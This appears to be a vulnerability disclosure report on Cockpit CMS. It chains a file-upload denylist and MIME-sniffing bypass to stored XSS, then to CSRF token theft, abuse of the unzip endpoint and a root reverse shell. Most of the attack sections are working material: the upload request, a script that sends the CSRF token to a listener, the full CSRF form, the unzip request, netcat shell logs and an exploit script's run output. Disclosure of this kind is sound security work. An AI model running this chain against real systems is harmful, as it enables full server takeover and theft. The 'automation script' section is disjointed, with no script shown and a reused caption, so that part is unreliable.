# Cockpit CMS: Stored XSS via File Upload to RCE

> Chain: incomplete extension denylist + MIME sniffing bypass → stored XSS → CSRF-protected unzip endpoint abused → arbitrary PHP written to web root → remote code execution.

## Vuln 1: Stored XSS via File Upload → RCE

The assets upload endpoint checks a file extension denylist and sniffs the MIME type, but the
denylist misses `.shtml` and the MIME check can be fooled by prepending a `GIF89a` magic-byte
header to an HTML payload. The result: an HTML/JS file gets stored and later served back by the
browser as executable HTML.

Upload request: note the `GIF89a` prefix tricking the MIME sniffer, and the `.shtml` extension
that isn't on the denylist:

```
POST /assets/upload HTTP/1.1
Host: localhost:8080
Content-Type: multipart/form-data; boundary=----...
...
------...
Content-Disposition: form-data; name="file"; filename="test.shtml"
Content-Type: application/x-php

GIF89a
<html>
<body>
<script>alert("XSS")</script>
</body>
</html>
------...--
```

![Burp request uploading the .shtml payload](../evidence/image.png)

The server accepts it and returns the stored path:

![Burp response showing the stored asset path](../evidence/image2.png)

Visiting the stored file confirms the script executes in-browser on the app's own origin:

`http://localhost:8080/storage/uploads/2026/10/28/test_uid_6ae2341b02d15.shtml`

![Alert box firing from the stored .shtml file](../evidence/image3.png)

**Why this works:** the vulnerable logic in Cockpit's assets controller builds a denylist that's
missing `shtml`, and sniffs MIME from file content rather than validating it against the claimed
extension:

```php
$forbiddenExtension = ['bat', 'exe', 'cab', 'php', 'phar', 'phtml', 'htaccess'];
$forbiddenMime = [
    'application/x-php', 'application/x-sh', 'text/html', 'application/xhtml+xml',
];

if (isset($files['name']) && is_array($files['name'])) {
    // ... MIME is detected via finfo on file content, so a GIF89a prefix
    // makes a stored HTML file register as image/gif.
}
```

![Source showing the forbidden extension/MIME arrays](../evidence/image4.png)

## Severity (first pass): Medium, not Critical, and why

Two things cut the raw impact of the XSS alone:

1. **Auth + permission required to upload.** This isn't an unauthenticated bug: it needs a
   specific role with upload rights, which pushes it toward "self-XSS-adjacent, but stored and
   shareable" rather than zero-auth critical.
2. **`HttpOnly` on session cookies.** Kills silent cookie theft via `document.cookie`, so the
   attack has to pivot to something else.

Stored XSS with `HttpOnly` cookies is still dangerous, though, because the attacker's script runs
*inside* the authenticated session of whoever views the link:

- `fetch()`/`XMLHttpRequest` from the XSS context still carries the session cookie automatically,
  so admin APIs are reachable if there's no separate (or DOM-readable) CSRF token.
- Anything non-`HttpOnly` (`localStorage`, `sessionStorage`, CSRF tokens embedded in the page)
  is readable.
- In-app phishing/pivoting (fake login forms, redirects) is possible.
- **The big one:** if a higher-privileged user ever views the uploaded asset (asset manager,
  moderation queue, "recent uploads" widget), this flips from "attacker XSS's themselves" to
  "upload-permission user compromises an admin." That's the horizontal → vertical escalation path
  that actually matters for scoring.

Suggested CVSS 3.1 for the XSS alone: `AV:N/AC:L/PR:L/UI:R/S:C/C:L/I:L/A:N` → ~5.4 (Medium),
bumped toward High (~7.x) once same-site privilege escalation to an admin viewer is demonstrated.

## Escalating: stealing the CSRF token

Cockpit exposes its CSRF token as a `data-csrf` attribute on `<html>`, readable from the DOM by
any script running on the origin, including our stored XSS. First PoC just exfiltrates it to a
listener to confirm it's reachable:

```html
<!DOCTYPE html>
<html>
<body>
<script>
  fetch("http://localhost:8080")
    .then(r => r.text())
    .then(body => {
      const doc = new DOMParser().parseFromString(body, "text/html");
      const csrf = doc.documentElement.getAttribute("data-csrf");
      return fetch("http://localhost:9001/test?data-csrf=" + encodeURIComponent(csrf ?? ""),
                   { mode: "no-cors" });
    });
</script>
</body>
</html>
```

## Weaponizing the token: CSRF into `/finder/api` unzip

With a valid CSRF token in hand, the next step is calling the file manager's `unzip` action on a
zip we control, so its contents land on disk. First attempt (submitted manually, no token):

```html
<form action="http://localhost:8080/finder/api" method="GET">
  <input type="hidden" name="cmd" value="unzip">
  <input type="hidden" name="path" value="/">
  <input type="hidden" name="zip" value="storage/uploads/2026/10/28/probe_uid_6ae1e8f55967b.zip">
  <input type="hidden" name="root" value="">
  <button type="submit">Submit test request</button>
</form>
```

This failed: the endpoint is CSRF-protected. Final working version fetches a fresh token first,
then submits the form with it attached:

```html
<!DOCTYPE html>
<html>
<body>
  <h2>CSRF PoC - Unzip endpoint</h2>
  <form id="csrfForm" action="http://localhost:8080/finder/api" method="GET">
    <input type="hidden" name="cmd" value="unzip">
    <input type="hidden" name="path" value="/">
    <input type="hidden" name="zip" value="storage/uploads/2026/10/28/test_uid_6ae24331a92f8.zip">
    <input type="hidden" name="root" value="#root:">
    <input type="hidden" name="xcsrftoken" id="xcsrftoken" value="">
    <button type="submit" disabled>Submit test request</button>
  </form>
  <script>
    const form = document.getElementById("csrfForm");
    const button = form.querySelector("button");
    fetch("http://localhost:8080")
      .then(r => r.text())
      .then(body => {
        const doc = new DOMParser().parseFromString(body, "text/html");
        const csrf = doc.documentElement.getAttribute("data-csrf");
        if (!csrf) throw new Error("data-csrf not found");
        document.getElementById("xcsrftoken").value = csrf;
        button.disabled = false;
      });
  </script>
</body>
</html>
```

![Page rendering the CSRF PoC form, token fetched automatically](../evidence/image5.png)

Firing the form confirms the unzip call succeeds and the zip's contents (including our planted
`shell.php`) are extracted straight into web root. The same extension/MIME checks applied to
direct uploads are never re-applied to files pulled out of an archive:

```
GET /finder/api?cmd=unzip&path=%2F&zip=storage%2Fuploads%2F2026%2F10%2F28%2Ftest_uid_6ae24c6ca2d2.zip&root=%23root%3A&xcsrftoken=...
...
HTTP/1.1 200 OK
{"success":true}
```

![Burp request/response for the successful unzip call](../evidence/image6.png)

## Getting a shell

With `shell.php` now sitting in web root, hitting it triggers the reverse shell:

`http://localhost:8080/shell.php`

![Browser navigating to shell.php](../evidence/image7.png)

```
┌──(kali@kali)-[~/Desktop/CVE-Hunt/Cockpit]
└─$ rlwrap nc -nlvp 4444
listening on [any] 4444 ...
connect to [192.168.1.9] from (UNKNOWN) [172.17.0.2] 44578
/bin/sh: 0: can't access tty; job control turned off
# id
uid=0(root) gid=0(root) groups=0(root)
```

![Netcat catching the reverse shell as root](../evidence/image8.png)

A directory listing on the box confirms the planted files landed in `storage/uploads`:

![Terminal showing the uploaded shell.php and zip on disk](../evidence/image9.png)

## Proving the privilege-escalation path (low-priv uploader → admin RCE)

To confirm the real-world impact, not just "attacker XSS's themselves", the chain was replayed
end-to-end as a low-privileged account, with an admin viewing the resulting link.

First, a low-privilege role with only the `Upload assets` permission:

![Creating the MEMBER role with upload-only permissions](../evidence/image10.png)

Then a user assigned to that role:

![Creating the low-privilege "user" account](../evidence/image11.png)

```
user:Passw0rd!
```

Logged in as that low-privilege user, the automation script below runs the full chain (login →
build `shell.php`+zip → upload zip → upload the self-triggering CSRF/XSS page → wait for an admin
to open the link):

```
┌──(kali@kali)-[~/Desktop/CVE-Hunt/Cockpit]
└─$ python3 xss_poc.py localhost 8080 user Passw0rd!
[+] By Default netcat listener will be listening on port 4444 on 192.168.1.9
[+] Login status: 200
[+] Created shell.php and test.zip
[+] Zip Upload Status: 200
[+] XSS Upload status: 200
[+] CSRF malicious file uploaded successfully
[+] Link =  http://localhost:8080/storage/uploads/2026/10/28/test_uid_6ae272bbaf8e8.shtml
[+] Waiting for administrator to execute the file
```

As admin, simply opening the uploaded link is enough: the page auto-fetches a fresh admin CSRF
token and submits the unzip request on the admin's behalf:

`http://localhost:8080/storage/uploads/2026/10/28/test_uid_6ae272bbaf8e8.shtml`

The listener catches a root shell again, this time triggered purely by the admin's browser:

```
└─$ rlwrap nc -nlvp 4444
listening on [any] 4444 ...
connect to [192.168.1.9] from (UNKNOWN) [172.17.0.2] 59048
# id
uid=0(root) gid=0(root) groups=0(root)
```

<!-- confirms: low-priv uploader + one admin page view = full RCE as root -->

### Automation script (`exploit.py`)

A role named `MEMBER` is created.

![Create MEMBER role](../evidence/image12.png)

The role is given asset-upload permission.

![Asset-upload permission](../evidence/image13.png)

Create the test user

A separate test user is created.

![Create test user](../evidence/image14.png)

The user is assigned the `MEMBER` role.

![Assign MEMBER role](../evidence/image15.png)

Confirm the account

The screenshots show the account creation confirmation and the user's session.

![User created](../evidence/image16.png)

![User session](../evidence/image17.png)

Revshell executed successfully:

![Creating the low-privilege "user" account](../evidence/image11.png)


### The chain (headline finding)

`#1 + #2 → #3 → (CSRF defeat) → #4 → RCE`

| | |
|---|---|
| **Vector** | `AV:N/AC:L/PR:L/UI:R/S:C/C:H/I:H/A:H` |
| **Score** | **9.0, Critical** |
| **Preconditions** | Authenticated, upload-only (lowest-priv) account; superadmin views the uploaded file once |
| **Impact** | Full remote code execution as the service account running the unzip job (web root write → direct PHP execution) |


